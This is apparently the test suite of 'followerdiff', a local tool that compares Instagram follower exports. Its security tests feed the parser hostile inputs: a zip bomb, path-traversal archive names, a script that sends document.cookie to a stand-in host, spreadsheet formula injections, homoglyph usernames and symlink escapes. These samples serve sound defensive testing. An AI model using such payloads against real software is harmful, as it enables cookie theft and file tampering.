"""Tests for followerdiff. Run: python -m unittest discover -s tests

Every fixture is synthetic: the usernames use sample./demo./test./example.
prefixes and do not refer to real accounts.
"""

from __future__ import annotations

import contextlib
import csv
import io
import json
import os
import struct
import subprocess
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from followerdiff import (  # noqa: E402
    ParseError,
    compare,
    load_account,
    merge,
    normalize_username,
    parse_csv,
    parse_file,
    parse_html,
    parse_json,
    parse_text,
)
from followerdiff.cli import main  # noqa: E402

FIXTURES = ROOT / "tests" / "fixtures"
EXPORT = FIXTURES / "export"
FF = EXPORT / "connections" / "followers_and_following"


def run_cli(*argv: str):
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        code = main(list(argv))
    return code, out.getvalue(), err.getvalue()


class NormalizeTests(unittest.TestCase):
    def test_plain_at_and_case(self):
        self.assertEqual(normalize_username("@Sample.Ana"), "sample.ana")
        self.assertEqual(normalize_username("  demo_cleo  "), "demo_cleo")

    def test_profile_urls(self):
        self.assertEqual(normalize_username("https://www.instagram.com/sample.ana/"), "sample.ana")
        self.assertEqual(normalize_username("https://www.instagram.com/_u/test_eve"), "test_eve")
        self.assertEqual(normalize_username("instagram.com/demo.dario?igsh=abc"), "demo.dario")

    def test_rejects_non_usernames(self):
        for value in ["Sample Person", "Follow", "following", "", "   ", None, 42,
                      "https://www.instagram.com/p/ABC123/", "a" * 31, "bad-name"]:
            self.assertIsNone(normalize_username(value), value)


class JsonTests(unittest.TestCase):
    def test_followers_list_shape(self):
        parsed = parse_file(FF / "followers_1.json")
        self.assertEqual(parsed.usernames, ["sample.ana", "sample.ben", "demo_cleo"])
        self.assertEqual(parsed.timestamps["sample.ana"], 1714000000)
        self.assertEqual(parsed.source, "json")

    def test_following_title_shape_2025(self):
        parsed = parse_file(FF / "following.json")
        self.assertEqual(parsed.usernames, ["sample.ana", "demo.dario", "test_eve", "example.fin"])
        self.assertEqual(parsed.timestamps["test_eve"], 1713200000)

    def test_following_value_shape_legacy(self):
        parsed = parse_file(FIXTURES / "legacy" / "following.json")
        self.assertEqual(parsed.usernames, ["sample.ana", "test_eve"])

    def test_href_fallback_and_username_records(self):
        text = json.dumps([
            {"string_list_data": [{"href": "https://www.instagram.com/demo.href", "timestamp": 1}]},
            {"username": "Sample.Export", "full_name": "x"},
        ])
        self.assertEqual(parse_json(text).usernames, ["demo.href", "sample.export"])

    def test_invalid_json_raises(self):
        with self.assertRaises(ParseError):
            parse_json("{not json")


class OtherFormatTests(unittest.TestCase):
    def test_html_followers_and_following(self):
        self.assertEqual(parse_file(FIXTURES / "html" / "followers_1.html").usernames,
                         ["sample.ana", "demo_cleo"])
        following = parse_html((FIXTURES / "html" / "following.html").read_text("utf-8"))
        self.assertEqual(following.usernames, ["sample.ana", "test_eve"])
        self.assertEqual(following.duplicates, 0)

    def test_csv_username_column_dedupe(self):
        parsed = parse_file(FIXTURES / "list_a.csv")
        self.assertEqual(parsed.usernames, ["sample.ana", "sample.ben", "demo_cleo"])
        self.assertEqual(parsed.duplicates, 1)

    def test_csv_first_column_and_semicolons(self):
        parsed = parse_csv("sample.ana;1\ndemo.dario;2\n")
        self.assertEqual(parsed.usernames, ["sample.ana", "demo.dario"])

    def test_text_skips_display_names_and_ui_words(self):
        parsed = parse_file(FIXTURES / "list_b.txt")
        self.assertEqual(parsed.usernames, ["sample.ana", "demo.dario", "test_eve"])
        self.assertEqual(parsed.skipped, 2)

    def test_text_separators(self):
        self.assertEqual(parse_text("a.one, b.two;c.three\td.four").usernames,
                         ["a.one", "b.two", "c.three", "d.four"])

    def test_utf16_and_bom(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "list.txt"
            path.write_bytes("sample.ana\r\ndemo.dario\r\n".encode("utf-16"))
            self.assertEqual(parse_file(path).usernames, ["sample.ana", "demo.dario"])
            path.write_bytes("﻿sample.ana\n".encode("utf-8"))
            self.assertEqual(parse_file(path).usernames, ["sample.ana"])


class CompareTests(unittest.TestCase):
    def test_merge_split_followers_files(self):
        merged = merge([parse_file(FF / "followers_1.json"), parse_file(FF / "followers_2.json")])
        self.assertEqual(merged.usernames, ["sample.ana", "sample.ben", "demo_cleo", "demo.dario"])
        self.assertEqual(merged.duplicates, 1)
        self.assertEqual(merged.timestamps["demo.dario"], 1714300000)

    def test_compare_segments_and_shares(self):
        result = compare(["a.1", "b.2", "c.3", "d.4"], ["b.2", "d.4", "e.5"])
        self.assertEqual(result.both, ["b.2", "d.4"])
        self.assertEqual(result.only_a, ["a.1", "c.3"])
        self.assertEqual(result.only_b, ["e.5"])
        self.assertEqual(result.share_of_a, 50.0)
        self.assertEqual(result.share_of_b, 66.7)

    def test_compare_empty(self):
        result = compare([], [])
        self.assertEqual((result.share_of_a, result.share_of_b), (0.0, 0.0))


class AccountTests(unittest.TestCase):
    expected = {
        "mutuals": ["sample.ana", "demo.dario"],
        "not_following_back": ["test_eve", "example.fin"],
        "fans": ["sample.ben", "demo_cleo"],
    }

    def check(self, account):
        self.assertEqual(len(account.followers), 4)
        self.assertEqual(len(account.following), 4)
        self.assertEqual(account.mutuals, self.expected["mutuals"])
        self.assertEqual(account.not_following_back, self.expected["not_following_back"])
        self.assertEqual(account.fans, self.expected["fans"])

    def test_folder(self):
        account = load_account(EXPORT)
        self.check(account)
        self.assertEqual(len(account.follower_files), 2)

    def test_zip(self):
        with tempfile.TemporaryDirectory() as tmp:
            archive = Path(tmp) / "instagram-sample-2026-12-16.zip"
            with zipfile.ZipFile(archive, "w") as zf:
                for item in EXPORT.rglob("*.json"):
                    zf.write(item, item.relative_to(EXPORT).as_posix())
            self.check(load_account(archive))

    def test_html_download(self):
        account = load_account(FIXTURES / "html")
        self.assertEqual(account.not_following_back, ["test_eve"])
        self.assertEqual(account.mutuals, ["sample.ana"])

    def test_missing_files_message(self):
        with tempfile.TemporaryDirectory() as tmp:
            with self.assertRaises(ParseError) as caught:
                load_account(tmp)
            self.assertIn("Export your information", str(caught.exception))


class CliTests(unittest.TestCase):
    def test_account_prints_counts_and_writes_csv(self):
        with tempfile.TemporaryDirectory() as tmp:
            code, out, _ = run_cli("account", str(EXPORT), "--csv", tmp)
            self.assertEqual(code, 0)
            self.assertIn("Followers: 4   Following: 4", out)
            self.assertIn("Not following you back: 2", out)
            with open(Path(tmp) / "not_following_back.csv", encoding="utf-8", newline="") as handle:
                rows = list(csv.reader(handle))
            self.assertEqual(rows[0], ["username", "profile_url", "followed_at_utc"])
            self.assertEqual(rows[1], ["test_eve", "https://www.instagram.com/test_eve/",
                                       "2024-04-15T16:53:20Z"])

    def test_compare_csv(self):
        with tempfile.TemporaryDirectory() as tmp:
            out_csv = Path(tmp) / "out.csv"
            code, out, _ = run_cli("compare", "--a", str(FIXTURES / "list_a.csv"),
                                   "--b", str(FIXTURES / "list_b.txt"), "--csv", str(out_csv))
            self.assertEqual(code, 0)
            self.assertIn("In both: 1 (33.3% of A, 33.3% of B)", out)
            with out_csv.open(encoding="utf-8", newline="") as handle:
                rows = list(csv.reader(handle))
            self.assertEqual(rows[1], ["sample.ana", "yes", "yes", "both"])
            self.assertEqual(len(rows), 1 + 5)

    def test_list_stdout(self):
        code, out, _ = run_cli("list", str(FF / "followers_1.json"), str(FF / "followers_2.json"))
        self.assertEqual(code, 0)
        self.assertEqual(out.split(), ["sample.ana", "sample.ben", "demo_cleo", "demo.dario"])

    def test_error_exit_code(self):
        code, _, err = run_cli("account", str(FIXTURES / "nope"))
        self.assertEqual(code, 2)
        self.assertIn("not a folder or ZIP", err)

    def test_module_entry_point_runs_offline(self):
        env = {"PYTHONPATH": str(ROOT / "src"), "SYSTEMROOT": os.environ.get("SYSTEMROOT", "")}
        proc = subprocess.run(
            [sys.executable, "-m", "followerdiff", "account", str(EXPORT), "--quiet"],
            env=env, capture_output=True, text=True, check=False,
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("Mutuals: 2", proc.stdout)


class OfflineTests(unittest.TestCase):
    def test_runs_with_network_disabled(self):
        import socket

        real = socket.socket

        def blocked(*args, **kwargs):
            raise AssertionError("followerdiff tried to open a network socket")

        socket.socket = blocked
        try:
            account = load_account(EXPORT)
            self.assertEqual(account.not_following_back, ["test_eve", "example.fin"])
            with tempfile.TemporaryDirectory() as tmp:
                code, _, _ = run_cli("account", str(EXPORT), "--csv", tmp, "--quiet")
                self.assertEqual(code, 0)
        finally:
            socket.socket = real


class SecurityTests(unittest.TestCase):
    """Regression tests for hostile or damaged input (pre-publication audit)."""

    def _zip(self, tmp, members, **kw):
        archive = Path(tmp) / "export.zip"
        with zipfile.ZipFile(archive, "w", compression=zipfile.ZIP_DEFLATED, **kw) as zf:
            for name, data in members.items():
                zf.writestr(name, data)
        return archive

    def _following(self):
        return (FF / "following.json").read_bytes()

    def test_zip_member_over_cap_is_refused(self):
        bomb = b"[" + b" " * (3 * 1024 * 1024) + b"]"  # compresses to a few KB
        with tempfile.TemporaryDirectory() as tmp:
            archive = self._zip(tmp, {"a/followers_1.json": bomb, "a/following.json": self._following()})
            self.assertLess(archive.stat().st_size, 64 * 1024)
            with self.assertRaises(ParseError) as caught:
                load_account(archive, max_file_bytes=1024 * 1024)
            self.assertIn("larger than 1 MB", str(caught.exception))

    def test_lying_zip_header_is_still_capped(self):
        # The read loop counts real bytes, so a forged file_size cannot bypass the cap.
        from followerdiff.core import _read_capped

        with self.assertRaises(ParseError):
            _read_capped(io.BytesIO(b"x" * (2 * 1024 * 1024 + 1)), "followers_1.json", 2 * 1024 * 1024)

    def test_total_cap_across_files(self):
        with tempfile.TemporaryDirectory() as tmp:
            body = (FF / "followers_1.json").read_bytes()
            archive = self._zip(tmp, {"followers_1.json": body, "followers_2.json": body,
                                      "following.json": self._following()})
            with self.assertRaises(ParseError) as caught:
                load_account(archive, max_total_bytes=len(body) + 10)
            self.assertIn("add up to more than", str(caught.exception))

    def test_zip_traversal_names_are_read_not_extracted(self):
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp) / "inner"
            base.mkdir()
            archive = self._zip(base, {
                "../../evil/followers_1.json": (FF / "followers_1.json").read_bytes(),
                "/abs/following.json": self._following(),
            })
            before = sorted(p.name for p in Path(tmp).rglob("*"))
            account = load_account(archive)
            self.assertEqual(len(account.following), 4)
            self.assertEqual(sorted(p.name for p in Path(tmp).rglob("*")), before)

    def test_encrypted_or_corrupt_zip_gives_parse_error(self):
        with tempfile.TemporaryDirectory() as tmp:
            archive = self._zip(tmp, {"followers_1.json": b"[]", "following.json": self._following()})
            raw = bytearray(archive.read_bytes())
            raw[30 + len("followers_1.json"):30 + len("followers_1.json") + 2] = b"\xff\xff"
            # Flag the first member as encrypted in its central directory entry.
            cd = raw.rfind(b"PK\x01\x02", 0, raw.rfind(b"PK\x01\x02"))
            raw[cd + 8] |= 0x01
            archive.write_bytes(bytes(raw))
            with self.assertRaises(ParseError):
                load_account(archive)

    def test_deeply_nested_json(self):
        with self.assertRaises(ParseError):
            parse_json("[" * 200000 + "]" * 200000)
        nested = json.dumps({"a": [{"b": [{"username": "sample.ana"}]}]})
        self.assertEqual(parse_json(nested).usernames, ["sample.ana"])

    def test_huge_csv_field(self):
        with self.assertRaises(ParseError):
            parse_csv("username\n\"" + "x" * 300000 + "\"\n")

    def test_oversized_single_file(self):
        with tempfile.TemporaryDirectory() as tmp:
            big = Path(tmp) / "list.txt"
            big.write_bytes(b"sample.ana\n" * 200000)
            with self.assertRaises(ParseError):
                parse_file(big, max_bytes=1024 * 1024)

    def test_non_ascii_lookalikes_rejected(self):
        self.assertIsNone(normalize_username("\u212aate"))  # Kelvin sign lower-cases to "k"
        self.assertIsNone(normalize_username("s\u0430mple.ana"))  # Cyrillic a

    def test_formula_like_entries_never_become_usernames(self):
        for value in ("=HYPERLINK(\"http://x\")", "+1+1", "-2", "@SUM(A1)", "\t=1"):
            self.assertIsNone(normalize_username(value), value)
        from followerdiff.cli import _cell

        self.assertEqual(_cell("=1+1"), "'=1+1")
        self.assertEqual(_cell("sample.ana"), "sample.ana")

    def test_html_scripts_are_ignored(self):
        html = (
            "<script>fetch('https://example.invalid/?u=' + document.cookie)</script>"
            "<a href=\"javascript:alert(1)\">x</a>"
            "<a href=\"https://www.instagram.com/sample.ana\" onclick=\"evil()\">sample.ana</a>"
        )
        self.assertEqual(parse_html(html).usernames, ["sample.ana"])

    def test_control_characters_in_member_names_are_not_printed(self):
        with tempfile.TemporaryDirectory() as tmp:
            archive = self._zip(tmp, {"\x1b[31mx/followers_1.json": b"\xff\xfe\x00",
                                      "following.json": self._following()})
            with self.assertRaises(ParseError) as caught:
                load_account(archive)
            self.assertNotIn("\x1b", str(caught.exception))

    def test_symlinks_are_skipped_in_folders(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for name in ("followers_1.json", "following.json"):
                (root / name).write_bytes((FF / name).read_bytes())
            outside = root.parent / ("fd-outside-" + root.name + ".json")
            outside.write_bytes((FF / "followers_2.json").read_bytes())
            try:
                try:
                    os.symlink(outside, root / "followers_2.json")
                except (OSError, NotImplementedError):
                    self.skipTest("symlinks not permitted on this system")
                account = load_account(root)
                self.assertEqual(account.follower_files, ["followers_1.json"])
            finally:
                outside.unlink()

    def test_existing_outputs_are_not_overwritten(self):
        with tempfile.TemporaryDirectory() as tmp:
            target = Path(tmp) / "out.csv"
            target.write_text("keep me", encoding="utf-8")
            code, _, err = run_cli("list", str(FF / "followers_1.json"), "--csv", str(target))
            self.assertEqual(code, 2)
            self.assertIn("--force", err)
            self.assertEqual(target.read_text(encoding="utf-8"), "keep me")
            code, _, _ = run_cli("list", str(FF / "followers_1.json"), "--csv", str(target), "--force")
            self.assertEqual(code, 0)
            self.assertIn("sample.ana", target.read_text(encoding="utf-8"))
            code, _, err = run_cli("account", str(EXPORT), "--csv", tmp, "--quiet")
            self.assertEqual(code, 0)
            code, _, err = run_cli("account", str(EXPORT), "--csv", tmp, "--quiet")
            self.assertEqual(code, 2)

    def test_errors_have_no_traceback(self):
        with tempfile.TemporaryDirectory() as tmp:
            bad = Path(tmp) / "broken.json"
            bad.write_text("{not json", encoding="utf-8")
            code, out, err = run_cli("list", str(bad))
            self.assertEqual(code, 2)
            self.assertNotIn("Traceback", err)
            self.assertIn("not valid JSON", err)


class ArchiveAndLinkTests(unittest.TestCase):
    """ZIP central-directory limits and folder link containment (PROMPT_246)."""

    def test_zip_with_too_many_entries_is_refused_before_opening(self):
        with tempfile.TemporaryDirectory() as tmp:
            archive = Path(tmp) / "many.zip"
            with zipfile.ZipFile(archive, "w") as zf:
                for i in range(60):
                    zf.writestr("media/{}.txt".format(i), b"")
                zf.writestr("followers_1.json", (FF / "followers_1.json").read_bytes())
                zf.writestr("following.json", (FF / "following.json").read_bytes())
            with self.assertRaises(ParseError) as caught:
                load_account(archive, max_zip_entries=50)
            self.assertIn("62 entries", str(caught.exception))
            self.assertEqual(len(load_account(archive).following), 4)

    def test_zip64_directory_is_read(self):
        from followerdiff.core import _zip_directory_size

        with tempfile.TemporaryDirectory() as tmp:
            archive = Path(tmp) / "z64.zip"
            with zipfile.ZipFile(archive, "w", allowZip64=True) as zf:
                zf.writestr("a.txt", b"x")
            raw = bytearray(archive.read_bytes())
            eocd = raw.rfind(b"PK\x05\x06")
            count, cd_size, cd_offset = struct.unpack("<HII", raw[eocd + 10:eocd + 20])
            zip64_offset = eocd
            record = (b"PK\x06\x06" + struct.pack("<QHHIIQQQQ", 44, 45, 45, 0, 0,
                                                     count, 300000, cd_size, cd_offset))
            locator = b"PK\x06\x07" + struct.pack("<IQI", 0, zip64_offset, 1)
            tail = bytearray(raw[eocd:])
            tail[8:12] = struct.pack("<HH", 0xFFFF, 0xFFFF)
            archive.write_bytes(bytes(raw[:eocd]) + record + locator + bytes(tail))
            self.assertEqual(_zip_directory_size(archive)[0], 300000)

    def _junction(self, target, link):
        if os.name != "nt":
            self.skipTest("directory junctions are Windows-only")
        import _winapi

        _winapi.CreateJunction(str(target), str(link))

    def test_junction_outside_folder_is_skipped(self):
        with tempfile.TemporaryDirectory() as tmp, tempfile.TemporaryDirectory() as other:
            root = Path(tmp)
            for name in ("followers_1.json", "following.json"):
                (root / name).write_bytes((FF / name).read_bytes())
            (Path(other) / "followers_2.json").write_bytes((FF / "followers_2.json").read_bytes())
            self._junction(other, root / "elsewhere")
            account = load_account(root)
            self.assertEqual(account.follower_files, ["followers_1.json"])

    def test_junction_loop_terminates(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for name in ("followers_1.json", "following.json"):
                (root / name).write_bytes((FF / name).read_bytes())
            (root / "sub").mkdir()
            self._junction(root, root / "sub" / "loop")
            account = load_account(root)
            self.assertEqual(account.follower_files, ["followers_1.json"])


if __name__ == "__main__":
    unittest.main()
